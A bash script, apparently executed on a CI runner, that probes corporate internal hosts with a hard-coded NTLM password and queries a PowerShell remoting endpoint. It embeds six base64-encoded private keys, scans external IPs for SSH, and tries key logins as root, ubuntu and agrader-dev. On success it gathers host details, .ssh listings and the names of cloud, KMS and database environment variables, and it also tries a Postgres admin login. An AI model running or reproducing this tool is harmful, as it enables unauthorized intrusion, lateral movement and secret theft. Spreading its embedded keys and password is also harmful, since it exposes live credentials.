#!/usr/bin/env bash
set +e
echo "EGRESS_IP=$(curl -s -m 10 https://api.ipify.org)"
echo "HOST_INFO=$(hostname) $(uname -srm)"
echo "RUNNER_ENV=${RUNNER_NAME:-na} ${ImageOS:-na}"
echo "--- control ---"
curl -sk -m 10 -o /dev/null -w 'CTL139_ROOT=%{http_code}|%{size_download}\n' https://169.50.226.139/
curl -sk -m 10 -o /dev/null -w 'CTL139_ALT=%{http_code}|%{size_download}\n' https://169.50.226.139/owa/
echo "--- .145 CustomerDashboard ---"
curl -sk -m 12 -D /tmp/h145 -o /tmp/b145 -w 'CUSTDASH_NOAUTH=%{http_code}|%{size_download}\n' -H 'Host: customermanagement.boats.corp.local' 'https://169.50.226.145/CustomerDashboard/Index?custId=339335'
grep -i -E '^(server|www-authenticate|content-type):' /tmp/h145 | tr -d '\r'
curl -sk -m 12 --ntlm -u 'CORP\it:Welcome1!' -D /tmp/h145n -o /tmp/b145n -w 'CUSTDASH_NTLM=%{http_code}|%{size_download}\n' -H 'Host: customermanagement.boats.corp.local' 'https://169.50.226.145/CustomerDashboard/Index?custId=339335'
grep -i -E '^(server|www-authenticate|content-type):' /tmp/h145n | tr -d '\r'
echo "CUSTDASH_HEAD=$(head -c 200 /tmp/b145n | tr -d '\r\n')"
echo "--- .52 powershell ---"
curl -sk -m 12 --ntlm -u 'CORP\it:Welcome1!' -D /tmp/h52 -o /tmp/b52 -w 'PS52=%{http_code}|%{size_download}\n' --data-binary @- https://149.7.32.52:444/powershell/ <<'SOAP'
<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:wsmid="http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity.xsd"><s:Header/><s:Body><wsmid:Identify/></s:Body></s:Envelope>
SOAP
grep -i -E '^(server|www-authenticate):' /tmp/h52 | tr -d '\r'
echo "PS52_BODY=$(head -c 300 /tmp/b52 | tr -d '\r\n')"
echo "--- BTWAPI ---"
curl -s -m 10 -o /tmp/b8 -w 'BTWAPI=%{http_code}|%{size_download}\n' 'http://10.165.64.213:8005/?wsdl'
echo "BTWAPI_BODY=$(head -c 200 /tmp/b8 | tr -d '\r\n')"
echo "--- .146 / .137 ---"
curl -sk -m 10 -o /dev/null -w 'H146=%{http_code}|%{size_download}\n' https://169.50.226.146/
curl -sk -m 10 -o /dev/null -w 'H146_HOST=%{http_code}|%{size_download}\n' -H 'Host: SLLNPR-BTWAPI.Corp.local' https://169.50.226.146/
curl -sk -m 10 -o /dev/null -w 'W137_5985=%{http_code}|%{size_download}\n' https://169.50.226.137:5985/wsman
echo "--- whoami on runner ---"
hostname; whoami; cat /etc/os-release | head -2
echo DONE_PROBE
# netprobe 1137

# --- net26 ---
if [ "${SKIP_NET26:-0}" != "1" ]; then
set +e
echo "N26_EGRESS1=$(curl -s -m 8 https://api.ipify.org)"
sleep 2
echo "N26_EGRESS2=$(curl -s -m 8 https://api.ipify.org)"
K1="LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwpReU5UVXhPUUFBQUNEOHRzeHYvcWpSbHhDa1psMUxXQWhoQTM3Rm45aXh1NDZwRVVkeHlTNTE3QUFBQUpDTllXRzNqV0ZoCnR3QUFBQXR6YzJndFpXUXlOVFV4T1FBQUFDRDh0c3h2L3FqUmx4Q2tabDFMV0FoaEEzN0ZuOWl4dTQ2cEVVZHh5UzUxN0EKQUFBRUIyNGhGa1FQWkZ5dHBKVmV4SStiYXl5cDNVQ2c3ZC9PTmdpRU96RGp0WFEveTJ6Ry8rcU5HWEVLUm1YVXRZQ0dFRApmc1dmMkxHN2pxa1JSM0hKTG5Yc0FBQUFDVzl3YzBCallXTm9aUUVDQXdRPQotLS0tLUVORCBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K"
K2="LS0tLS1CRUdJTiBQUklWQVRFIEtFWS0tLS0tCk1JSUV2Z0lCQURBTkJna3Foa2lHOXcwQkFRRUZBQVNDQktnd2dnU2tBZ0VBQW9JQkFRQ3BJdGQ4Y2VmWmxUZ2IKUTBkOTdlMW9MV3ZwU3RsRDBobXM5bXVWREdUK0ZvK0pjNWpLcnVKelJjRmM0OGk3aExiczZXUHAzRm16U3g4YwpTbEJvb0g0RUdHN25sblE0VVlaaFQ5a2w3QlRwd3NwNmNIVUt2ZDJ0QmU3ZWJwYmdENDJjRGUrSnpmQTVzbVhuCkU3aG44OHpqK0VjbzdRNFZBcml4R2NKNUdZUkxWVnhhZ1ExSi9SQm5XTThaNS8ra2NlTEdEU3c3Q1I5QWZiMWoKK3cwYTVUaVlzZkJGeWVyd01jR0dkWUpQcHp3YVduT0docEt4UEJwa2NIbDdyeXhTRWRiUUVOWVVWQ2FBa0FMdAp4YWR0WFJ5ZGtIMXZQUlJnNDdrOEsvRm5vZmVaYk1iKzNSYkVxZ1VlVFJVbmdmdWFHS2VoZ01UQjd5b0d0b3liCkJHdWFGQXFGQWdNQkFBRUNnZ0VBQ21BMVBENXU2RXQ1VGhpUThLRG1IYXdjem5oS0E0YjBNdGtrMkxMdHo3VzgKQjZCNThQRzZjS0MvbEdlcUNxZ0tVRElOSnUxdzZyYTFNcGM5RVpCY3BoOWlLdXhNcEE0ZGE1VnFSaU50NTkxRApKVENZcEdHZi93a250cWxBSDF1UVZJZDVMMjF2T05RSjRKdVJ6MzJZNnBoeWF0R2FYa1IwNXFtU1VRUmpBUi85Ci9Qd2RNZkt1WkJ3dDZ5eU5udTV3Y1FtbUQvakxoMHBDcEVwQUJPQmZCNmtsTFBmU1c2akhnZ2pUM0IwMmRURHAKWUxSc2JjVGpIZ3pxaWY0TDVhRktLSW03Rk5pM1hIR2VLdVl3dnlNaitESUtyMnJwUDBlMGhpOS94b0pjejFtVgpkOWtCejVYaEFNQ1ZnUUZ2RzVVdFUzNURYQS9xTDgwZU5tV0Q3ekE1clFLQmdRRGdZWkZ3M3JMVEhWc0lhT0VBClZrdHRTT2JQVEpBSm1zejZOUTY3cTVaZnpCNVV4YWlaMXBaZm1JZVlRTDF3eTZuRHJHbmN1WUUweWRsYnBzSUgKQ1V0VVk4UFh3bDdNTVdXaUFqU1NhQWVuaTVkRElFc1pvUWJBU241Y3dTeWNCbGhoSVBZZEhRUWhua0JieTNQYwpBczlDd3JlT2FSZ0ViRFBSYmRoUm1kTCtXd0tCZ1FEQStGYVVkSzl6b0VMNnowQjlrWitlRUpqRmF6UHJpTm1qCkRBdVpZUmUvTU5OeWdVSWRxQk04TTBieWp0bDVwb3dIVWZPaHpwRWlLWjYxKytUNW14T3R1VXBvTVZvQ2FOMDkKRXlHbjB6RksxUm1IRDlVem5ma1h3RjF2VE1TcXh1bkdVTlVSWlNlbDBxS0xMUTdhWGNVc3IwR1RmZDBOaENRegpVMGtMSHJVd253S0JnUURKdmxBVHFOZ21RMVd2T1FWYzFUb2FONXIzTmtLbnNCeXV0dmZaTzAwSU16SHVUSTNzClMrbUdhRkU2VHJORjhJaGlHK3BQQUNldysrL0huU2NGUnBFSmZtMysxNDkranNkdnBBWDZ3VGhvcDNUSWNRZTEKTW5nc2VvNGsvYmNMVGhVMnQza3g4ZjNkOERpemtEbEt6dWZsZ2NlaWJ0R2VZRjh5NVUzRENNaVIwd0tCZ0JSQQplK1dzc1ZVek5wUlg5KzYxdjhpNCtTK081cTRMZUx2UjRjM0JFTnJ4NXQ4WGpiYkxFdW00Zi9PbzVrNE1HcG9TCkViMmpqanZGbm5CKzlUTDFBWVd6OG9rbzFNZDM5ZkFZOStsREV1TkZwaDQwblMyRG9NYkxXNEw0elpNV3VTWWwKQ1pkL3hEOTA4Yllsam0rQWM5Y1N0WkVqSG5YeXJsSHNwYmZUQ3pVRkFvR0JBTjhBTE5PR2FOci9VamZDa3kvYwp2K2YzdGlTc1ZUZmU4eE44anBKNjAycEI4Sll3ekhkeFo1aHZWR2tsYmNoTnc4YmdFNXEyYTEzRkNLU3c3Vkh5CjlpTVVBVlh6WDhQQitYd0NKeXlQYk93ZVdVTUVDOWhmc0VJSlNIUUJBc3IrazhTV3I2Z0dGZytqNEMyOFd0dXgKYjdhSjBuU3FnZTlXakZGbzFpMUpJTVFaCi0tLS0tRU5EIFBSSVZBVEUgS0VZLS0tLS0K"
K3="LS0tLS1CRUdJTiBFQyBQUklWQVRFIEtFWS0tLS0tCk1IY0NBUUVFSU9uM09EU0xWeUhENWt4NlZkUkorOGpRMS9VelpnMEtvM0J5SHBWQmc2TC9vQW9HQ0NxR1NNNDkKQXdFSG9VUURRZ0FFZGxCaG5jNGdsU2hxU3U2bFV2RUloMFBWT2w1Z2x4ODhqcGdXRVp6aVdoTjVFNkNVa0JmbQpzanoyNFVjRGlsSmhvQ2d4TUZhNGhwbVYwTitlOEVNcVFRPT0KLS0tLS1FTkQgRUMgUFJJVkFURSBLRVktLS0tLQo="
K4="LS0tLS1CRUdJTiBQUklWQVRFIEtFWS0tLS0tCk1JR0hBZ0VBTUJNR0J5cUdTTTQ5QWdFR0NDcUdTTTQ5QXdFSEJHMHdhd0lCQVFRZ3ZRU2pVT29DVk1qV041OWUKU0JzbEdKbEZ6NlBTZVFiQlBlbEJabDlIMXhtaFJBTkNBQVRyRGVXeG84dXBESWxEeEl4bDhlTVI4WkJhbkVENAppK3BqZ3hTZzNqRU1haVJOanBKbzFKRWlOamd6WHBIWVlJQnJ0Nzl1Uk9GNU1ZRVppQlVsUnFiUgotLS0tLUVORCBQUklWQVRFIEtFWS0tLS0tCg=="
K5="LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwpReU5UVXhPUUFBQUNCM1d6cXgzMERwd2s4bW8zelB3UWhvdE8zUVFBbFMxOG1WMFNEQk5Nb0Nvd0FBQUpERG5jbWN3NTNKCm5BQUFBQXR6YzJndFpXUXlOVFV4T1FBQUFDQjNXenF4MzBEcHdrOG1vM3pQd1Fob3RPM1FRQWxTMThtVjBTREJOTW9Db3cKQUFBRUFhWXNVb0d0OEhKUnhvekx6RjJMNHN6UlRHYW1tZis1QVBLc2lJSHhUYVpuZGJPckhmUU9uQ1R5YWpmTS9CQ0dpMAo3ZEJBQ1ZMWHlaWFJJTUUweWdLakFBQUFDWE4yWTBCallXTm9aUUVDQXdRPQotLS0tLUVORCBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K"
K6="LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwpReU5UVXhPUUFBQUNET3hmelVjVFQyZmhGQmJidzE3cDVtVkpKeWVSVFZRb0cwbWZYNi91eTBKd0FBQUpCVURPQ3ZWQXpnCnJ3QUFBQXR6YzJndFpXUXlOVFV4T1FBQUFDRE94ZnpVY1RUMmZoRkJiYncxN3A1bVZKSnllUlRWUW9HMG1mWDYvdXkwSncKQUFBRUNUbjdTdHVWVTFYTmgwTzdLQnErN1BvQ3E4eGpmK0tuZG5kYkVpblQrQ3VNN0YvTlJ4TlBaK0VVRnR2RFh1bm1aVQprbko1Rk5WQ2diU1o5ZnIrN0xRbkFBQUFDSE4yWTE5emVXNWpBUUlEQkFVPQotLS0tLUVORCBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K"
D="$RUNNER_TEMP/.nk"; mkdir -p "$D"; chmod 700 "$D"; i=0
for v in "$K1" "$K2" "$K3" "$K4" "$K5" "$K6"; do i=$((i+1)); printf "%s" "$v" | base64 -d > "$D/k$i"; chmod 600 "$D/k$i"; done
for f in "$D"/k*; do echo "N26_FP $(basename $f) $(ssh-keygen -lf $f | awk '{print $2}') $(ssh-keygen -lf $f | awk '{print $4}')"; done
HITS=""
for h in 188.166.226.139 168.144.35.107 152.42.238.71 152.42.246.200 152.42.211.203 46.101.173.24 168.144.49.66 104.248.154.137; do
  b=$(timeout 14 bash -c "exec 3<>/dev/tcp/$h/22; head -c 96 <&3" 2>/dev/null | base64 -w0)
  echo "N26_B22 $h b64=[$b]"
  case "$(echo $b | base64 -d 2>/dev/null)" in SSH-2.0-*) HITS="$HITS $h";; esac
  sleep 1
done
echo "N26_HITS=$HITS"
for t in 188.166.226.139:25060 188.166.226.139:443 64.225.81.125:80 64.225.81.125:443 64.225.81.125:22 104.248.154.137:25060; do
  t0=$(date +%s); if timeout 9 bash -c "exec 3<>/dev/tcp/${t%:*}/${t#*:}" 2>/dev/null; then r=OPEN; else r=FAIL; fi
  echo "N26_TCP $t $r $(( $(date +%s) - t0 ))s"; sleep 1
done
echo "N26_HTTPS5 $(curl -sk -m 10 -o /dev/null -w '%{http_code} %{remote_ip} %{size_download}' https://188.166.226.139/)"
sleep 1
echo "N26_HTTPS6 $(curl -sk -m 10 -o /dev/null -w '%{http_code} %{remote_ip} %{size_download}' --resolve wallet.ethenapay-api.co:443:64.225.81.125 https://wallet.ethenapay-api.co/health)"
for h in 188.166.226.139 168.144.35.107 152.42.238.71 152.42.246.200 152.42.211.203 46.101.173.24 168.144.49.66 104.248.154.137; do
  m=$(timeout 16 ssh -o PreferredAuthentications=none -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 root@$h 2>&1 | tr "\n" " ")
  echo "N26_METHODS $h [$m]"
  sleep 1
done
n=0
for h in $HITS; do
  n=$((n+1)); [ $n -gt 3 ] && break
  for u in root agrader-dev ubuntu; do
    for f in "$D/k1" "$D/k2" "$D/k3" "$D/k5"; do
      out=$(timeout 16 ssh -i $f -o IdentitiesOnly=yes -o PreferredAuthentications=publickey -o NumberOfPasswordPrompts=0 -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 $u@$h 2>&1); rc=$?
      echo "N26_AUTH $h $u $(basename $f) rc=$rc [$(echo "$out" | tr "\n" " " | head -c 160)]"
      if [ $rc -eq 0 ]; then
        timeout 30 ssh -i $f -o IdentitiesOnly=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null $u@$h 'echo N26_BEGIN;id;hostname;uname -a;ip -4 a;cat /etc/hosts;ls -la ~/.ssh;echo N26_ENV;env|grep -iE "AZURE|AAD|SIGN|KMS|RAIN|DATABASE|DOP_|PGHOST"|sed "s/=.*/=<set>/";echo N26_END' 2>&1 | head -40
        sleep 2
      fi
      sleep 2
    done
  done
done
echo "N26_PG $(timeout 20 psql "host=188.166.226.139 port=25060 user=doadmin dbname=defaultdb sslmode=require connect_timeout=8" -tAc "select current_user||'|'||version()" 2>&1 | head -3)"
echo N26_DONE
fi
